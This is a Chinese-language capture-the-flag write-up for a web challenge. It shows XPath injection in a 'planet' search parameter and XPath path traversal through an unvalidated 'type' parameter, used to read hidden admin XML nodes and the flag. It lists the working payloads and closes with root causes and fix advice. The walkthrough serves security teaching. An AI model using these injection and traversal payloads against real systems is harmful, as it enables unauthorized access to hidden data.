# Galactic Breach Writeup

## 题目类型

Web

## 题目入口

首页只有一个明显功能点：

```
<a href="search.php" class="cta">Explore Planets</a>
```

进入 `search.php` 后，可以按：

- `galaxy`
- `planet`
- `type`

去查询数据。

------

## 一、初步分析

抓包后，请求格式如下：

```
POST /search.php HTTP/1.1
Host: 173.212.252.46:7855
Content-Type: application/x-www-form-urlencoded

galaxy=&planet=Xenon+Prime&type=gases
```

前端虽然是下拉框，但后端实际只认 POST 参数，所以可以直接在 Burp 改参数值。

------

## 二、发现不是 SQL 注入，而是 XPath 注入

最开始对 `planet` 参数加入单引号：

```
galaxy=&planet=Mercury'&type=gases
```

页面直接报错，关键报错信息为：

```
SimpleXMLElement::xpath()
```

这说明后端不是在查 SQL，而是在用 **XML + XPath** 查询数据。

------

## 三、确认 XPath 注入成立

对 `planet` 参数进行布尔测试。

### 真条件

```
galaxy=&planet=Mercury' or '1'='1&type=gases
```

返回多条结果。

### 假条件

```
galaxy=&planet=Mercury' and '1'='2&type=gases
```

返回：

```
No data found.
```

由此确认：

## `planet` 参数存在 XPath 注入

------

## 四、发现 `type` 参数可控 XPath 路径

把 `type` 改成：

```
type=*
```

请求：

```
galaxy=&planet=Mercury&type=*
```

返回：

- Mercury
- Ferrum, Silicates
- Helium, Hydrogen Traces

这说明后端大概率是用类似下面的 XPath：

```
//planet[name='$planet']/$type
```

或者：

```
//planet[...]/$type
```

也就是说：

## `type` 参数是直接拼进 XPath 路径里的

所以这题可以同时利用：

- `planet` 做 XPath 注入
- `type` 做 XPath 路径遍历

------

## 五、通过路径遍历枚举 XML 结构

继续用 `type` 做路径遍历，先看同层节点：

```
galaxy=&planet=Mercury&type=../*[last()]/*
```

返回：

- Mars
- Hematite, Olivine
- Carbon Dioxide, Argon

说明当前层后面还有隐藏 planet 节点。

继续试：

```
galaxy=&planet=Mercury&type=../*[last()-1]/*
```

返回：

- Earth
- Quartz, Diamond
- Oxygen, Nitrogen

再试第 4 个字段：

```
galaxy=&planet=Mercury&type=../*[last()-1]/*[4]
```

返回：

- Humans, Intelligent Dolphins

这说明每个隐藏 planet 节点结构大概是：

1. name
2. minerals
3. gases
4. populations

说明我们已经成功读到前端没有显示的隐藏 XML 数据。

------

## 六、继续向上枚举根节点

再向上走两层，尝试枚举 root 下的隐藏节点。

测试时发现：

```
galaxy=&planet=Mercury&type=../../*[6]/*[1]/*[1]/*
```

返回：

- Administrator
- Full access
- Jimmy García

而：

```
galaxy=&planet=Mercury&type=../../*[5]/*[1]/*[1]
```

只返回正常星球数据，例如：

- Solarium

说明：

- root 下前 5 个节点大概率是正常 galaxy 数据
- 第 6 个节点是隐藏管理数据节点

------

## 七、最终拿 flag

既然已经定位到第 6 个隐藏节点，就直接在这个隐藏节点下搜索包含 `SoterCTF` 的文本。

最终 payload：

```
galaxy=&planet=Mercury&type=../../*[6]//*[contains(text(),'SoterCTF')]
```

成功返回 flag。

------

## 八、完整利用思路总结

这题核心不是 SQL 注入，而是：

## XPath 注入 + XPath 路径遍历

利用链如下：

1. 通过报错识别后端使用 `SimpleXMLElement::xpath()`
2. 用 `planet` 参数确认 XPath 注入成立
3. 用 `type=*` 确认 `type` 参数可直接控制 XPath 路径
4. 通过 `../`、`../../`、`last()`、下标枚举 XML 结构
5. 发现 root 下第 6 个隐藏节点
6. 用：

```
../../*[6]//*[contains(text(),'SoterCTF')]
```

直接检索 flag 文本

------

## 九、关键 Payload 记录

### 1. 确认 XPath 注入

```
galaxy=&planet=Mercury' or '1'='1&type=gases
galaxy=&planet=Mercury' and '1'='2&type=gases
```

### 2. 确认 `type` 可控路径

```
galaxy=&planet=Mercury&type=*
```

### 3. 枚举隐藏 planet

```
galaxy=&planet=Mercury&type=../*[last()]/*
galaxy=&planet=Mercury&type=../*[last()-1]/*
galaxy=&planet=Mercury&type=../*[last()-1]/*[4]
```

### 4. 枚举隐藏根节点

```
galaxy=&planet=Mercury&type=../../*[6]/*[1]/*[1]/*
```

### 5. 最终拿 flag

```
galaxy=&planet=Mercury&type=../../*[6]//*[contains(text(),'SoterCTF')]
```

------

## 十、漏洞成因

后端存在两个问题：

### 1. `planet` 参数直接拼接进 XPath 表达式

导致 XPath 注入。

### 2. `type` 参数未做白名单校验

导致用户可以任意控制 XPath 路径，进行目录式遍历，最终读到隐藏节点。

------

## 十一、修复建议

### 对 `planet`

- 不要直接拼接进 XPath
- 对引号、逻辑符号做严格处理
- 改用安全查询方式或预定义过滤逻辑

### 对 `type`

- 必须做白名单限制，只允许：
  - `minerals`
  - `gases`
  - `populations`

### 对错误信息

- 关闭详细报错
- 不要把 `SimpleXMLElement::xpath()`、文件路径、行号直接返回给用户